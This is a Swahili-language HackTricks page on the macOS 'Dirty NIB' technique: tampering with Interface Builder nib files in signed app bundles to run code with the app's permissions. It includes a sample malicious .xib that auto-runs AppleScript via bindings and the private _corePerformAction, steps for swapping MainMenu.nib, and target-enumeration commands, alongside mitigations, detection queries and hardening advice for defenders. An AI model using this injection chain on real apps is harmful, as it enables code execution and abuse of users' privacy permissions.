# <span class="translation-source-anchor" id="macos-dirty-nib"></span>NIB Chafu ya macOS

{{#include ../../../banners/hacktricks-training.md}}

NIB Chafu inarejelea matumizi mabaya ya faili za Interface Builder (.xib/.nib) ndani ya kifurushi cha programu ya macOS kilichotiwa saini ili kutekeleza mantiki inayodhibitiwa na mshambuliaji ndani ya mchakato lengwa, na hivyo kurithi ruhusa zake na ruhusa za TCC. Mbinu hii iliandikwa kwa mara ya kwanza na xpn (MDSec), kisha ikajumlishwa na kupanuliwa kwa kiasi kikubwa na Sector7, ambao pia walieleza hatua za Apple za kupunguza hatari katika macOS 13 Ventura na macOS 14 Sonoma.<sup>[[1]](#references)[[2]](#references)</sup> Kwa maelezo ya msingi na uchunguzi wa kina, tazama marejeo mwishoni.

> Kwa kifupi
> • Kabla ya macOS 13 Ventura: kubadilisha MainMenu.nib ya kifurushi (au nib nyingine inayopakiwa wakati wa kuwasha) kungeweza kutekeleza kwa uhakika uingizaji wa msimbo kwenye mchakato na mara nyingi kupandisha kiwango cha ruhusa.  
> • Tangu macOS 13 (Ventura), na kuboreshwa zaidi katika macOS 14 (Sonoma): uthibitishaji wa kina wakati wa uzinduzi wa kwanza, ulinzi wa kifurushi, Vikwazo vya Uzinduzi, na ruhusa mpya ya TCC ya “Usimamizi wa Programu” kwa kiasi kikubwa huzuia programu zisizohusiana kuchezea nib baada ya programu kuzinduliwa. Mashambulizi bado yanaweza kuwezekana katika hali nadra (kwa mfano, zana za msanidi programu yuleyule zinazorekebisha programu zake, au vituo vya amri ambavyo mtumiaji ameviruhusu kutumia Usimamizi wa Programu/Ufikiaji Kamili wa Diski).

## <span class="translation-source-anchor" id="what-are-nibxib-files"></span>Faili za NIB/XIB ni nini

Faili za Nib (kifupi cha NeXT Interface Builder) ni grafu za vitu vya UI zilizohifadhiwa katika mfululizo zinazotumiwa na programu za AppKit. Xcode za kisasa huhifadhi faili za .xib za XML zinazoweza kuhaririwa, ambazo hukompailiwa kuwa .nib wakati wa ujenzi. Programu ya kawaida hupakia UI yake kuu kupitia `NSApplicationMain()`, ambayo husoma ufunguo wa `NSMainNibFile` kutoka kwa Info.plist ya programu na kuunda grafu ya vitu wakati wa utekelezaji.

Mambo muhimu yanayowezesha shambulio hili:
- Upakiaji wa NIB huunda matukio ya aina yoyote ya darasa la Objective‑C bila kuhitaji yafuate NSSecureCoding (kipakiaji cha nib cha Apple hutumia `init`/`initWithFrame:` kama mbadala wakati `initWithCoder:` haipatikani).
- Cocoa Bindings zinaweza kutumiwa vibaya kuita mbinu wakati nib zinapoundwa, ikiwemo miito iliyounganishwa inayohitaji mwingiliano wa mtumiaji.


## <span class="translation-source-anchor" id="dirty-nib-injection-process-attacker-view"></span>Mchakato wa kuingiza NIB Chafu (mtazamo wa mshambuliaji)

Mtiririko wa kawaida kabla ya Ventura:
1) Unda .xib hasidi
- Ongeza kitu cha `NSAppleScript` (au madarasa mengine ya “gadget” kama vile `NSTask`).
- Ongeza `NSTextField` ambayo kichwa chake kina mzigo wa programu (kwa mfano, AppleScript au hoja za amri).
- Ongeza kitu kimoja au zaidi cha `NSMenuItem` kilichounganishwa kupitia bindings ili kuita mbinu kwenye kitu lengwa.

2) Anzisha kiotomatiki bila mibofyo ya mtumiaji
- Tumia bindings kuweka target/selector ya kipengee cha menyu, kisha uite mbinu ya faragha `_corePerformAction` ili kitendo kianzishwe kiotomatiki wakati nib inapopakiwa. Hii huondoa hitaji la mtumiaji kubofya kitufe.

Mfano mdogo wa mnyororo wa uanzishaji kiotomatiki ndani ya .xib (umefupishwa kwa uwazi):
```xml
<objects>
  <customObject id="A1" customClass="NSAppleScript"/>
  <textField id="A2" title="display dialog \"PWND\""/>
  <!-- Menu item that will call -initWithSource: on NSAppleScript with A2.title -->
  <menuItem id="C1">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="initWithSource:"/>
      <binding name="Argument" destination="A2" keyPath="title"/>
    </connections>
  </menuItem>
  <!-- Menu item that will call -executeAndReturnError: on NSAppleScript -->
  <menuItem id="C2">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="executeAndReturnError:"/>
    </connections>
  </menuItem>
  <!-- Triggers that auto‑press the above menu items at load time -->
  <menuItem id="T1"><connections><binding keyPath="_corePerformAction" destination="C1"/></connections></menuItem>
  <menuItem id="T2"><connections><binding keyPath="_corePerformAction" destination="C2"/></connections></menuItem>
</objects>
```
Hii hutekeleza AppleScript yoyote katika mchakato lengwa wakati nib inapopakiwa.<sup>[[1]](#references)</sup> Minyororo ya kina zaidi inaweza:
- Unda madarasa yoyote ya AppKit (kwa mfano, `NSTask`) na uite mbinu zisizohitaji hoja kama `-launch`.
- Ite selekta zozote zenye hoja za kitu kupitia ujanja wa binding ulioelezwa hapo juu.
- Pakia AppleScriptObjC.framework ili kuunganisha na Objective‑C na hata kuita API mahususi za C.
- Kwenye mifumo ya zamani ambayo bado ina Python.framework, unganisha na Python kisha utumie `ctypes` kuita vitendaji vyovyote vya C (utafiti wa Sector7).<sup>[[2]](#references)</sup>

3) Badilisha nib ya programu
- Nakili target.app hadi eneo linaloweza kuandikika, badilisha, kwa mfano, `Contents/Resources/MainMenu.nib` na nib hasidi, kisha endesha target.app. Kabla ya Ventura, baada ya ukaguzi wa mara moja wa Gatekeeper, uzinduzi uliofuata ulifanya ukaguzi wa sahihi wa juu juu tu, kwa hiyo rasilimali zisizoweza kutekelezwa (kama .nib) hazikukaguliwa tena.

Mfano wa mzigo wa AppleScript kwa jaribio linaloonekana:
```applescript
set theDialogText to "PWND"
display dialog theDialogText
```


## <span class="translation-source-anchor" id="modern-macos-protections-venturamontereysonomasequoia"></span>Ulinzi wa kisasa wa macOS (Ventura/Monterey/Sonoma/Sequoia)

Apple ilianzisha hatua kadhaa za kupunguza hatari za kimfumo ambazo hupunguza kwa kiasi kikubwa uwezekano wa kutumia Dirty NIB kwenye macOS ya kisasa:<sup>[[2]](#references)</sup>
- Uhakiki wa kina wakati wa uzinduzi wa kwanza na ulinzi wa bundle (macOS 13 Ventura)
  - Programu yoyote inapozinduliwa kwa mara ya kwanza (iwe imetengwa kwa alama ya karantini au la), ukaguzi wa kina wa sahihi hukagua rasilimali zote za bundle. Baadaye, bundle hulindwa: ni programu kutoka kwa msanidi huyo huyo (au zilizoidhinishwa waziwazi na programu) pekee zinazoweza kurekebisha yaliyomo. Programu nyingine zinahitaji ruhusa mpya ya TCC ya “App Management” ili kuandika ndani ya bundle ya programu nyingine.
- Vizuizi vya Uzinduzi (macOS 13 Ventura)
  - Programu za mfumo/programu zilizojumuishwa na Apple haziwezi kunakiliwa kwingine na kuzinduliwa; hii huzuia mbinu ya “kunakili hadi /tmp, kurekebisha, kisha kuendesha” kwa programu za mfumo wa uendeshaji.
- Maboresho katika macOS 14 Sonoma
  - Apple iliimarisha App Management na kurekebisha njia zilizojulikana za kukwepa ulinzi (kwa mfano, CVE‑2023‑40450) zilizobainishwa na Sector7. Python.framework iliondolewa mapema zaidi (macOS 12.3), na kuvunja baadhi ya minyororo ya kuongeza marupurupu.
- Mabadiliko ya Gatekeeper/Karantini
  - Kwa mjadala mpana zaidi kuhusu Gatekeeper, asili ya programu na mabadiliko ya ukaguzi yaliyoathiri mbinu hii, tazama ukurasa uliorejelewa hapa chini.

> Athari za kiutendaji
> • Kwenye Ventura+ kwa kawaida huwezi kurekebisha .nib ya programu ya mtu mwingine isipokuwa mchakato wako uwe na App Management au uwe umetiwa saini kwa Team ID sawa na lengwa (kwa mfano, zana za msanidi programu).  
> • Kutoa ruhusa ya App Management au Full Disk Access kwa ganda/vituo vya amri hufungua tena eneo hili la hatari ya mashambulizi kwa vitendo vyovyote vinavyoweza kutekeleza msimbo katika muktadha wa kituo hicho.


### <span class="translation-source-anchor" id="addressing-launch-constraints"></span>Kushughulikia Vizuizi vya Uzinduzi

Vizuizi vya Uzinduzi huzuia kuendesha programu nyingi za Apple kutoka maeneo yasiyo chaguomsingi kuanzia Ventura. Ikiwa ulitegemea mtiririko wa kazi wa kabla ya Ventura, kama vile kunakili programu ya Apple hadi saraka ya muda, kurekebisha `MainMenu.nib` na kuizindua, tarajia kwamba hilo halitafaulu kwenye >= 13.0.


## <span class="translation-source-anchor" id="enumerating-targets-and-nibs-useful-for-research--legacy-systems"></span>Kuhesabu lengwa na nib (muhimu kwa utafiti/mifumo ya zamani)

- Tafuta programu ambazo UI yake inaendeshwa na nib:
```bash
find /Applications -maxdepth 2 -name Info.plist -exec sh -c \
  'for p; do if /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" >/dev/null 2>&1; \
   then echo "[+] $(dirname "$p") uses NSMainNibFile=$( /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" )"; fi; done' sh {} +
```
- Tafuta rasilimali za nib zinazoweza kutumika ndani ya kifurushi:
```bash
find target.app -type f \( -name "*.nib" -o -name "*.xib" \) -print
```
- Thibitisha saini za msimbo kwa kina (itashindwa ikiwa ulichezea rasilimali na hukutia saini upya):
```bash
codesign --verify --deep --strict --verbose=4 target.app
```

> Dokezo: Kwenye macOS za kisasa, pia utazuiwa na ulinzi wa kifurushi/TCC unapojaribu kuandika kwenye kifurushi cha programu nyingine bila idhini inayofaa.


## <span class="translation-source-anchor" id="detection-and-dfir-tips"></span>Vidokezo vya ugunduzi na DFIR

- Ufuatiliaji wa uadilifu wa faili kwenye rasilimali za vifurushi
  - Fuatilia mabadiliko ya mtime/ctime kwenye `Contents/Resources/*.nib` na rasilimali nyingine zisizotekelezeka katika programu zilizosakinishwa.
- Kumbukumbu zilizounganishwa na tabia ya michakato
  - Fuatilia utekelezaji wa AppleScript usiotarajiwa ndani ya programu za GUI, na michakato inayopakia AppleScriptObjC au Python.framework. Mfano:
    ```bash
    log stream --info --predicate 'processImagePath CONTAINS[cd] ".app/Contents/MacOS/" AND (eventMessage CONTAINS[cd] "AppleScript" OR eventMessage CONTAINS[cd] "loadAppleScriptObjectiveCScripts")'
    ```
- Tathmini za kina
  - Tekeleza `codesign --verify --deep` mara kwa mara kwenye programu muhimu ili kuhakikisha rasilimali zinabaki salama.
- Muktadha wa ruhusa
  - Kagua ni nani/nini aliye na TCC “App Management” au Ufikiaji Kamili wa Diski (hasa vituo vya amri na mawakala wa usimamizi). Kuondoa ruhusa hizi kwenye makasha ya amri ya matumizi ya jumla huzuia kuwezesha tena kwa urahisi uchezewaji wa mtindo wa Dirty NIB.


## <span class="translation-source-anchor" id="defensive-hardening-developers-and-defenders"></span>Uimarishaji wa ulinzi (watengenezaji na watetezi)

- Pendelea UI inayoundwa kwa programu au punguza vitu vinavyoundwa kutoka kwenye nib. Epuka kujumuisha madarasa yenye uwezo mkubwa (kwa mfano, `NSTask`) kwenye grafu za nib, na epuka miunganisho inayoweza kuita selectors kwa njia isiyo ya moja kwa moja kwenye vitu visivyobainishwa.
- Tumia runtime iliyoimarishwa pamoja na Uthibitishaji wa Maktaba (ambao tayari ni kiwango cha kawaida kwa programu za kisasa). Ingawa hii haizuii yenyewe uingizaji wa nib, huzuia upakiaji rahisi wa msimbo asilia na kuwalazimisha washambuliaji kutumia payload za uandishi pekee.
- Usiombe wala kutegemea ruhusa pana za App Management katika zana za matumizi ya jumla. Ikiwa MDM inahitaji App Management, tenga muktadha huo na makasha ya amri yanayotumiwa na watumiaji.
- Thibitisha mara kwa mara uadilifu wa kifurushi cha programu yako na uhakikishe mifumo yako ya masasisho inaweza kurekebisha rasilimali za kifurushi yenyewe.


## <span class="translation-source-anchor" id="related-reading-in-hacktricks"></span>Usomaji unaohusiana katika HackTricks

Pata maelezo zaidi kuhusu Gatekeeper, karantini na mabadiliko ya asili yanayoathiri mbinu hii:

{{#ref}}
../macos-security-protections/macos-gatekeeper.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [xpn – DirtyNIB (maelezo ya awali yenye mfano wa Pages)](https://blog.xpnsec.com/dirtynib/)
- [2] [Sector7 – Kuonyesha uingizaji wa michakato: kutumia faili za nib kushambulia programu zote za macOS (Aprili 5, 2024)](https://sector7.computest.nl/post/2024-04-bringing-process-injection-into-view-exploiting-all-macos-apps-using-nib-files/)

{{#include ../../../banners/hacktricks-training.md}}
